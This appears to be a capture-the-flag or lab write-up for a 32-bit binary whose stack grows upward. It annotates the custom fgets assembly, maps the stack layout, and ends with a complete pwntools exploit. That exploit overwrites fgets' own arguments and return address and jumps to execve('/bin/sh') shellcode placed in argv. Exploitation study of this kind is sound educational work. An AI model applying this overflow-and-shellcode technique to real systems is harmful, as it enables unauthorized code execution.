## Description
So, ghidra was pretty much useless, we have to get our hands dirty and read the assembly for this one, but that's expected. We can see right off the bat, we're not really using any push/pop instructions in this upside down universe. We instead use mov and add to push to the upside down stack.  
```
mov [esp], <register or value>
add esp, 0x4
``` 
Anyway, `main` calls `start`, which uses the helper functions `syscall0`, `syscall2`, `syscall3`. These are helper functions which allow making 0,2,3 argument syscalls respectively. After the function prints out `"Please input something"`, it calls `fgets`. 

"How does the libc fgets handle the upside down stack?", I wondered. 

 As I would soon discover, it doesn't. Because this `fgets` is no ordinary libc function. It is actually fgets' evil counterpart from the upside down universe. 
```c
fgets:
   0x08049211 <+0>:     add    esp,0x4
   0x08049214 <+3>:     mov    DWORD PTR [esp],ebp       ; push ebp
   0x08049217 <+6>:     add    esp,0x4
   0x0804921a <+9>:     mov    ebp,esp
   0x0804921c <+11>:    add    esp,0x8
   0x0804921f <+14>:    mov    DWORD PTR [ebp+0x0],0x0     ; counter
   0x08049226 <+21>:    jmp    0x804927f <fgets+110>
   0x08049228 <+23>:    mov    edx,DWORD PTR [ebp-0xc]	; edx = param c (likely buffer)
   0x0804922b <+26>:    mov    eax,DWORD PTR [ebp-0x14]	; eax = param  
   0x0804922e <+29>:    mov    DWORD PTR [esp],0x1		; push 1 (read 1 byte by calling fgets)
   0x08049235 <+36>:    add    esp,0x4
   0x08049238 <+39>:    mov    DWORD PTR [esp],edx		; push edx ( buffer)
   0x0804923b <+42>:    add    esp,0x4
   0x0804923e <+45>:    mov    DWORD PTR [esp],eax		; push eax 
   0x08049241 <+48>:    add    esp,0x4
   0x08049244 <+51>:    mov    DWORD PTR [esp],0x3		; push 3 (read syscall id)
   0x0804924b <+58>:    add    esp,0x4
   0x0804924e <+61>:    add    esp,0x4
   0x08049251 <+64>:    call   0x80491d1 <syscall3>		READ(STDIN, buffer, 0x1)
   0x08049256 <+69>:    sub    esp,0x10
   0x08049259 <+72>:    mov    DWORD PTR [ebp+0x4],eax	; local = output of syscall3
   0x0804925c <+75>:    cmp    DWORD PTR [ebp+0x4],0x0	; if syscall result < 0, return 
   0x08049260 <+79>:    jle    0x804928c <fgets+123>
   0x08049262 <+81>:    mov    eax,DWORD PTR [ebp-0xc]	; eax = buffer (breakpoint here to see what it’s checking against)
   0x08049265 <+84>:    movzx  eax,BYTE PTR [eax]		         ; eax = *buffer 
   0x08049268 <+87>:    cmp    al,0xa				
   0x0804926a <+89>:    jne    0x8049277 <fgets+102>		; if the byte != 0xa, jump (check for newline)
   0x0804926c <+91>:    mov    eax,DWORD PTR [ebp-0xc]	; else, null terminate & return 
   0x0804926f <+94>:    add    eax,0x1
   0x08049272 <+97>:    mov    BYTE PTR [eax],0x0
   0x08049275 <+100>:   jmp    0x804928d <fgets+124>
   0x08049277 <+102>:   add    DWORD PTR [ebp-0xc],0x1	; increment the ptr, and the count
   0x0804927b <+106>:   add    DWORD PTR [ebp+0x0],0x1
   0x0804927f <+110>:   mov    eax,DWORD PTR [ebp-0x10]	; condition check
   0x08049282 <+113>:   sub    eax,0x1				; last argument -1 compared with counter
   0x08049285 <+116>:   cmp    DWORD PTR [ebp+0x0],eax
   0x08049288 <+119>:   jl     0x8049228 <fgets+23>                      ; while ct < ebp - 0x10
   0x0804928a <+121>:   jmp    0x804928d <fgets+124>
   0x0804928c <+123>:   nop
   0x0804928d <+124>:   mov    esp,ebp				; Epilogue
   0x0804928f <+126>:   mov    ebp,DWORD PTR [ebp-0x4]           ;
   0x08049292 <+129>:   sub    esp,0x4
   0x08049295 <+132>:   sub    esp,0x4
   0x08049298 <+135>:   jmp    DWORD PTR [esp]
``` 

With some testing, I realized that no matter how much input I passed to the program, it wouldn't crash. Upon further examination, it was getting terminated after writing 7 bytes. Why 7? There's no such thing as a magic number. This universe, however different, is deterministic. 

So I looked closer. The only early termination conditions of fgets are if it reads a newline character from stdin, or if the `syscall3` fails and gives a negative result in `eax`. It wasn't getting terminated for a newline that early, as I sent a lot more than 7 bytes before the newline. So I set a breakpoint on the `int 0x80` instruction within `syscall3`, and sure enough, I could see that the `read` syscall was failing because it was trying to read from a file descriptor called 0x41. So our overflow ends up overwriting the parameter to the `fgets` function. To get a clearer picture, I drew out the state of the stack during `fgets`

```
ebp-0x1c > [???? from start function] 
ebp-0x18 > [??? from start function]
ebp-0x14 > [0x0 (file descriptor STDIN)]
ebp-0x10 > [0x200 (count)]
ebp-0xc   > [destination buffer]
ebp-0x8   > [return address to start]
ebp-0x4   > [saved ebp]
ebp          > [counter]
ebp+0x4  > [syscall result]
```
From some debugging, I saw that the buffer always lands at the address `ebp-0x1a`. So makes sense. After writing 6 bytes, the 7th byte lands in the memory reserved for the file descriptor. 

Now that we know the problem, we can work towards an exploitation technique. We can prevent corrupting the arguments by just writing the right values. We overwrite the file descriptor with itself (4 null bytes), the count doesn't really matter as long as we don't make it too small, so I chose to just write back 0x200. Now, the destination buffer is slightly trickier. fgets doesn't actually keep its own pointer to the next write location, it actually just keeps incrementing the buffer parameter to point to the byte it writes to. So, we have to just pass in the right value so when it's being overwritten, it will continue overwriting itself smoothly. Can do this by just calculating the offset from the buffer start and the number of bytes we have written thus far to get the correct pointer value. Finally, our return address. Since fgets ends by just doing a jmp [esp], overwriting this is all we need to redirect the control flow to wherever the hell we want. 

A return to libc attack would be difficult because we can't write any values on the stack-- the stack would switch directions when we go to libc, so it would be looking for arguments in the other direction, and we don't have much room to push them because we need our buffer pointer and other parameters to be unharmed in order for fgets to reach the ret. But that doesn't matter since we have a fully RWX stack-- so we can just throw our execve("/bin/sh") shellcode into an argument, and use that to overwrite our return address and get the shell. 

Fun one once you wrap your head around it.  






## Exploit

```python
#!/usr/bin/env python3
from pwn import *
import os 
import sys
context.update(arch='i386', os='linux')

BIN = "/home/lab03/upside-down/target"
DEBUG=False

argv = sys.argv
argc = len(argv)
if argc > 1 and argv[1] == '-d': 
    DEBUG=True
    
# so now, we need ot create a malicious symlink that will exec the code, then JMP into it. 

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''
bytecode = asm(shellcode)


args = [bytecode] 
if DEBUG: 
    p = gdb.debug([BIN] + args, env={}, gdbscript='''
    init-pwndbg
    #b *main
    #b *start
    b *fgets
    b *syscall3+32
    b *0x08049262
    b *0x08049355
    commands 3
    hexdump $ebp-0x20 12
    end
    continue
    ''')
else: 
    p = process([BIN] + args, env={})


payload = b'ABCDEF'
payload += p32(0x0) # make sure we're still reading from stdin
payload += p32(0x200) # reset it
payload += p32(0xffff9d84 + 14) # base address of buffer + 6 bytes for ABCDEF, 4 bytes for 0x00000000 (fd=STDIN), 4 bytes for counter
payload += p32(0xffffdfa9) # address of shellcode in argv[1]
p.sendline(payload)
p.interactive()
```
